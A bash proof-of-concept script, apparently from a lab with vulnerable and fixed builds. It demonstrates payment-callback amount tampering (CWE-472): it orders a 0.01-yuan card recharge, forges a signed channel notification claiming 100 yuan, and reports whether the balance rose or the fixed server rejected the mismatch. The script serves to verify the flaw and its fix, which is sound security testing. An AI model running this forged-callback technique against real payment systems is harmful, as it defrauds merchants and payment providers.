#!/usr/bin/env bash
# V1 金额篡改（CWE-472）
# 攻击思路：用 0.01 元下单，回调报文把 amountCent 改成 10000（100 元）。
# 判据：vuln 余额 +100.00；fixed 返回 409「回调金额与订单金额不一致」。
set -u
cd "$(dirname "$0")" || exit 1
. ./lib.sh

echo "== V1 金额篡改 =="
hr
login >/dev/null
CARD=$(ensure_card)
echo "卡号       : $CARD"

BEFORE=$(balance_of "$CARD")
echo "攻击前余额 : $(yuan "$BEFORE") 元"

ORDER=$(curl -s -X POST "$BASE/api/recharge/orders" \
  -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" \
  -d "{\"cardNo\":\"$CARD\",\"amountCent\":1,\"channelCode\":\"WECHAT\"}")
RNO=$(echo "$ORDER" | json_get rechargeNo)
echo "下单金额   : 0.01 元，订单号 $RNO"

TXN="V1-$RANDOM"
SIGN=$(sign_header_channel "WECHAT" "$RNO" "$TXN" 10000 "SUCCESS")

RESP=$(curl -s -X POST "$BASE/api/channel/notify/recharge" \
  -H "Content-Type: application/json" -H "X-Channel-Sign: $SIGN" \
  -d "{\"rechargeNo\":\"$RNO\",\"channelTxnNo\":\"$TXN\",\"amountCent\":10000,\"status\":\"SUCCESS\",\"channelCode\":\"WECHAT\"}")
echo "回调结果   : $RESP"

AFTER=$(balance_of "$CARD")
echo "攻击后余额 : $(yuan "$AFTER") 元"
hr
DELTA=$((AFTER - BEFORE))
echo "余额变化   : $(yuan "$DELTA") 元"
if [ "$DELTA" -ge 10000 ]; then
  echo ">>> 结论：漏洞存在。0.01 元订单实收 100.00 元（多出 $(yuan $((DELTA - 1))) 元）。"
elif echo "$RESP" | grep -q '不一致\|409'; then
  echo ">>> 结论：已修复。服务端按订单金额重算，金额不符直接拒绝。"
else
  echo ">>> 结论：未变更余额，请检查日志。"
fi